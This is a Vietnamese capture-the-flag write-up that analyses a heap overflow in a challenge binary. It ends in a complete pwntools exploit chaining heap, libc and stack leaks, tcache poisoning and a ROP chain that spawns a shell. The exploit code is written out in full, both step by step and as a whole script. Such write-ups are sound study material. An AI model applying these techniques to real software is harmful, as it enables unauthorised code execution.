# GENERAL

- Binary file: vuln

- Architecture: x86-64

- Vulnerable: Heap overflow

## Mitigation

<img width="737" height="255" alt="image" src="https://github.com/user-attachments/assets/1015f004-b949-45cc-87ec-7395628010e9" />

# IDA

### Main

<img width="1073" height="702" alt="image" src="https://github.com/user-attachments/assets/edd5a245-019b-4986-b5bf-ba64c122e6ce" />

Ở hàm main khởi chạy vòng lặp while và cho phép người dùng nhập vào `v4`. Từ đó chuyển hướng đến các hàm tương ứng với lựa chọn. Chỉ khi chọn 6 thì chương trình mới kết thúc.

### add()

<img width="845" height="726" alt="image" src="https://github.com/user-attachments/assets/36d325f4-8493-4f72-81ac-2b7d29d9a444" />

Tại hàm `add()` sử dụng một mảng products[48] để lưu các con trỏ đến vùng heap có kiểu dữ liệu product.

Người dùng nhập v1 và phần tử tương ứng khởi tạo một con trỏ. Mỗi con trỏ sẽ trỏ đến một vùng trong Heap có struct:

<img width="490" height="181" alt="image" src="https://github.com/user-attachments/assets/80bfe228-4170-43b7-8587-af9a23cb4ac4" />

# BUG DETECTION

<img width="777" height="621" alt="image" src="https://github.com/user-attachments/assets/4b896564-183c-4c21-a54f-634749703648" />

Tại đây ta có thể thấy hàm `strlen()` được sử dụng để lấy độ dài `buf->manufacturer`. Sau đó lấy độ dài đó cho người dùng nhập vào.

Vấn đề của đoạn mã lệnh này là nếu như ở cuối `buf->manufacturer` không có BYTE NULL và đằng sau còn có dữ liệu khác thì `strlen()` sẽ trả về giá trị hơn độ dài thực tế.

<img width="911" height="336" alt="Screenshot 2026-12-16 162118" src="https://github.com/user-attachments/assets/e8dd9028-7835-430e-a835-dbecd2822b29" />

Vốn `manufacturer` chỉ có kích thước 0x18 nhưng có thêm 2 BYTES chunk size đằng sau nên `strlen()` sẽ trả về 0x1a.

Lúc này lệnh `read()` sẽ cho phép ghi đè vượt khỏi `manufacturer` tạo ra lỗ hổng Heap overflow. 2 BYTES ghi đè tràn xuống, thay đổi được chunk size của chunk sau-`description`.

# EXPLOIT

## 1. Leak Heap

Đầu tiên leak Heap bằng cách nối chuỗi đến con trỏ `description`.

<img width="787" height="505" alt="image" src="https://github.com/user-attachments/assets/b289215a-9974-4d15-bcf4-dd946b11737c" />

Hàm `view()` có lệnh `printf()` với format là `%s`- in đến khi gặp NULL BYTE. Vì thế chỉ cần nhập full BYTE không NULL là nối được chuỗi leak Heap.

<img width="892" height="237" alt="Screenshot 2026-12-16 181810" src="https://github.com/user-attachments/assets/b0ff5b44-6217-4aa6-a73d-be2c3ca2acfb" />

- script:
```py
for i in range(9):    //tạo dư tài khoản tí nữa khai thác
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',b'A'*0x100)
    p.sendafter(b'manufacturer:',b'B'*0x18)

p.sendlineafter(b'choice:',b'2')          //view()
p.sendlineafter(b'Index:',str(0).encode())
p.recvuntil(b'\x10'*8)
heap_leak=u64(p.recv(6)+b'\x00\x00')
log.info('heap_leak: '+hex(heap_leak))
```
## 2. Leak libc

Để leak được libc thì ta cần chunk nằm trong unsorted bins và lỗ hổng Use-After-Free.

### Chunk overlap
Đầu tiên hãy xem ta khai thác được gì từ Heap overflow:

<img width="700" height="642" alt="Screenshot 2026-12-16 183253" src="https://github.com/user-attachments/assets/74c2344d-14a7-4c03-aeaf-a6bd4d4aee9f" />

Vì ta có lỗ hổng Heap overflow ghi đè được chunk size của `description`.

Bây giờ đổi chunk size từ 0x111 thành 0x161 để chunk `description` (0x110) overlap xuống chunk `product` (0x50). 

<img width="706" height="650" alt="Screenshot 2026-12-16 183211" src="https://github.com/user-attachments/assets/c086ab0c-5391-4950-bab3-5e429b3283dd" />

Chunk `description` bây giờ là 0x161 và bao hàm cả chunk `product` sau.

- Script:
```py
payload=b'B'*0x18
payload+=b'\x61\x01'
for i in range(8):
    p.sendlineafter(b'choice:',b'4')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',str(i).encode())
    p.sendafter(b'manufacturer:',payload)
```

Bức tranh toàn cảnh sẽ như thế này:

<img width="625" height="841" alt="image" src="https://github.com/user-attachments/assets/93cdfcf3-76dc-4783-a404-a12222308e11" />

Bây giờ `free()` các chunk này 8 lần để lấp đầy tcache bins và tràn xuống unsorted bins

### Double Free

Lý do thực tế của việc ghi đè chunk size thành 0x161 là để thực hiện double free.

<img width="717" height="446" alt="image" src="https://github.com/user-attachments/assets/4afaed97-4ce1-4e3a-91de-83cc24188cc6" />

Hãy để ý hàm `remove_product()` sẽ `free()` 2 con trỏ là `products[v1]->description` và `products[v1]`.

Mà nãy ta đã gộp `description` overlap lên chunk sau nên nó đã free cả `products[v1]` của index sau. Lúc này khi chọn index tiếp theo tiếp tục free thì sẽ tạo ra lỗ hổng Double free.

- Script:
```py
for i in range(8):
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'Index:',str(i).encode())
```

<img width="945" height="330" alt="Screenshot 2026-12-17 144544" src="https://github.com/user-attachments/assets/7c069f58-9288-4463-8703-f85a869ec060" />

Sau khi free xong 8 chunk thì ta có:

- 7 chunk 0x50 trong tcache bins
- 7 chunk 0x160 trong tcache bins
- 1 chunk 0x50 trong fast bins
- 1 chunk 0x160 trong unsorted bins

Trong các chunk 0x160 lại gồm cả `description` và `product` overlap lên nhau. Vì thế các chunk 0x160 trùng với các chunk 0x50.

Đồng thời thì ta có 1 chunk `0x160` nằm ở dưới unsorted bins. Bây giờ cần truy cập lên chunk đó.

Chunk trong unsorted bins đó bao gồm cả chunk `product[8]` vẫn chưa bị `free()`. Vì thế ta có thể leak `main_arena`.

- Script:

`malloc()` các chunk nằm trong bins ra để unsorted bị cắt ra chỉ còn 0x50:
```py
for i in range(8):
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',str(i).encode())
    p.sendafter(b'manufacturer:',b'B'*0x18)
```

<img width="932" height="567" alt="image" src="https://github.com/user-attachments/assets/9bc5c011-bdde-4ce5-8fc7-6bf11ccf6be4" />

Các giờ đây thì chunk 0x110 đã bị tách ra chỉ còn chunk `products[8]` nằm trong small bins để ta leak.

- Script:
```py
p.sendlineafter(b'choice:',b'2')
p.sendlineafter(b'Index:',str(8).encode())
p.recvuntil(b'Name: ')
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x21ad20
log.info('libc.address: '+hex(libc.address))
```

## 3. Leak Stack

Để leak được stack qua tcache bins thì có thể thực hiện theo các bước:

Safe-Linking → Fake chunk → Thay đổi con trỏ description → environ → Libc Stack.

Để ghi đè được con trỏ trong danh sách tcache bins thì cần có 1 chunk có bug Use-After-Free.
Vì thế ta `malloc()` để lấy chunk trong small bins (chunk nãy ta dùng để leak libc) rồi `free()` để đẩy vào tcache bins. Và `free()` thêm 1 chunk nữa để ghi đè fake chunk.

```py
p.sendlineafter(b'choice:',b'1')
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',b'B'*8)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'B'*0x18)

p.sendlineafter(b'choice:',b'3')
p.sendlineafter(b'Index:',str(0).encode())
p.sendlineafter(b'choice:',b'3')
p.sendlineafter(b'Index:',str(9).encode())
```

<img width="947" height="561" alt="image" src="https://github.com/user-attachments/assets/61b200be-41dc-4ff9-a4eb-f7bb7f24849f" />

Lúc này đã có 2 chunk trong tcache bins và bug Use-After-Free. Có thể ghi đè lên con trỏ tới chunk sau bằng địa chỉ ta muốn đến.

<img width="1815" height="536" alt="image" src="https://github.com/user-attachments/assets/5b42f7b3-0761-4bc8-901e-f19ae86d16a6" />

Ta sẽ tạo ra chunk nằm ngay sau `product[8]` để ghi đè `description`.

Khi edit để ghi đè fake chunk phải chú ý đến mã hóa safe-linking và việc vô tình ghi đè con trỏ chunk sau của bins 0x100.

- Script:
```py
pos=heap_leak+0x7f0
pos2=heap_leak+0x1380
xor=(heap_leak+0xac0)^(pos>>12)
xor2=(heap_leak+0xb00)^(pos2>>12)
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(8).encode())
p.sendafter(b'name:',p64(xor))
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',p64(xor2))
p.sendafter(b'manufacturer:',b'B'*0x18)
```

<img width="947" height="602" alt="Screenshot 2026-12-17 162140" src="https://github.com/user-attachments/assets/6b65fb14-ec1a-4861-b017-91026f098500" />

Ta đã tiết lập được fake chunk cho tcache bins 0x50 đến nơi ta có thể ghi đè con trỏ `description` của `product[8]`.

Và cũng tạo được 1 địa chỉ hợp lệ cho bins 0x100 để tránh bị lỗi khi `malloc()`.

Bây giờ ta tạo 2 product mới để thực hiện fake chunk.

- Script:
```py
p.sendlineafter(b'choice:',b'1')        //lấy chunk đầu ra
p.sendlineafter(b'Index:',str(0).encode())
p.sendafter(b'name:',b'A'*0x20)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x18)

payload=b'A'*0x18
payload+=p64(libc.sym['environ'])
p.sendlineafter(b'choice:',b'1')        //fake chunk
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',payload)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x8)
```

`product[9]` bây giờ đã ghi đè `environ` lên `description` của `product[8]`.

<img width="942" height="470" alt="image" src="https://github.com/user-attachments/assets/8cf32237-d953-4716-b17b-c127df3e1cc1" />

Bây giờ chỉ cần in ra nội dung để leak stack:

- Script:
```py
p.sendlineafter(b'choice:',b'2')
p.sendlineafter(b'Index:',str(8).encode())
p.recvuntil(b'Description: ')
stack_leak=u64(p.recv(6)+b'\x00\x00')
log.info('stack leak: '+hex(stack_leak))
```

## 4. Saved_rip overwrite

<img width="943" height="957" alt="image" src="https://github.com/user-attachments/assets/ab2834ba-5457-46b9-be3b-3e52c211be9b" />

Offset từ saved_rip đến stack_leak là 0x140.

Bây giờ edit lại `product[9]` (fake chunk lúc nãy) để ghi đè `description` bằng saved_rip.

- Script:
```py
saved_rip=stack_leak-0x140
payload=b'A'*0x18
payload+=p64(saved_rip)
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',payload)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x8)
```

<img width="946" height="461" alt="image" src="https://github.com/user-attachments/assets/dc000dbc-2466-40a5-bf5b-94a55c0d693a" />

`description` của `product[8]` đã bị đổi thành saved_rip. Bây giờ edit lại đưa ROPchain vào để thực thi system('/bin/sh').

-Script:
```py
pop_rdi=libc.address+0x000000000002a3e5
ret=libc.address+0x0000000000029139
payload=p64(ret)
payload+=p64(pop_rdi)+ p64(next(libc.search('/bin/sh')))
payload+=p64(libc.sym['system'])
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(8).encode())
p.sendafter(b'name:',b'A'*0x20)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',payload)
p.sendafter(b'manufacturer:',b'A'*0x8)
```

# RESULT

<img width="1076" height="487" alt="image" src="https://github.com/user-attachments/assets/a84d4b33-58ad-42d1-b991-30167b7494b3" />

# Full Script:

```py
#!/usr/bin/env python3
from pwn import *
context.binary=exe=ELF('./vuln_patched',checksec=False)
libc=ELF('./libc.so.6',checksec=False)
p=process(exe.path)

#LEAK HEAP
for i in range(9):
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',b'A'*0x100)
    p.sendafter(b'manufacturer:',b'B'*0x18)

p.sendlineafter(b'choice:',b'2')
p.sendlineafter(b'Index:',str(0).encode())
p.recvuntil(b'\x10'*8)
heap_leak=u64(p.recv(6)+b'\x00\x00')
log.info('heap_leak: '+hex(heap_leak))

#LEAK LIBC
payload=b'B'*0x18
payload+=b'\x61\x01'
for i in range(8):
    p.sendlineafter(b'choice:',b'4')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',str(i).encode())
    p.sendafter(b'manufacturer:',payload)

for i in range(8):
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'Index:',str(i).encode())

for i in range(8):
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'Index:',str(i).encode())
    p.sendafter(b'name:',str(i).encode()*0x20)
    p.sendlineafter(b'price:',str(0x10101010).encode())
    p.sendlineafter(b'score:',str(0x10101010).encode())
    p.sendafter(b'description:',str(i).encode())
    p.sendafter(b'manufacturer:',b'B'*0x18)

p.sendlineafter(b'choice:',b'2')
p.sendlineafter(b'Index:',str(8).encode())
p.recvuntil(b'Name: ')
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x21ad20
log.info('libc.address: '+hex(libc.address))


#LEAK STACK
p.sendlineafter(b'choice:',b'1')
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',b'B'*8)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'B'*0x18)

p.sendlineafter(b'choice:',b'3')
p.sendlineafter(b'Index:',str(0).encode())
p.sendlineafter(b'choice:',b'3')
p.sendlineafter(b'Index:',str(9).encode())

pos=heap_leak+0x7f0
pos2=heap_leak+0x1380
xor=(heap_leak+0xac0)^(pos>>12)
xor2=(heap_leak+0xb00)^(pos2>>12)
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(8).encode())
p.sendafter(b'name:',p64(xor))
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',p64(xor2))
p.sendafter(b'manufacturer:',b'B'*0x18)


p.sendlineafter(b'choice:',b'1')
p.sendlineafter(b'Index:',str(0).encode())
p.sendafter(b'name:',b'A'*0x20)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x18)

payload=b'A'*0x18
payload+=p64(libc.sym['environ'])
p.sendlineafter(b'choice:',b'1')
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',payload)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x8)

p.sendlineafter(b'choice:',b'2')
p.sendlineafter(b'Index:',str(8).encode())
p.recvuntil(b'Description: ')
stack_leak=u64(p.recv(6)+b'\x00\x00')
log.info('stack leak: '+hex(stack_leak))

# SAVED RIP OVERWRITE
saved_rip=stack_leak-0x140
payload=b'A'*0x18
payload+=p64(saved_rip)
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(9).encode())
p.sendafter(b'name:',payload)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',b'A'*0x100)
p.sendafter(b'manufacturer:',b'A'*0x8)

pop_rdi=libc.address+0x000000000002a3e5
ret=libc.address+0x0000000000029139
payload=p64(ret)
payload+=p64(pop_rdi)+ p64(next(libc.search('/bin/sh')))
payload+=p64(libc.sym['system'])
p.sendlineafter(b'choice:',b'4')
p.sendlineafter(b'Index:',str(8).encode())
p.sendafter(b'name:',b'A'*0x20)
p.sendlineafter(b'price:',str(0x10101010).encode())
p.sendlineafter(b'score:',str(0x10101010).encode())
p.sendafter(b'description:',payload)
p.sendafter(b'manufacturer:',b'A'*0x8)

p.interactive()
```





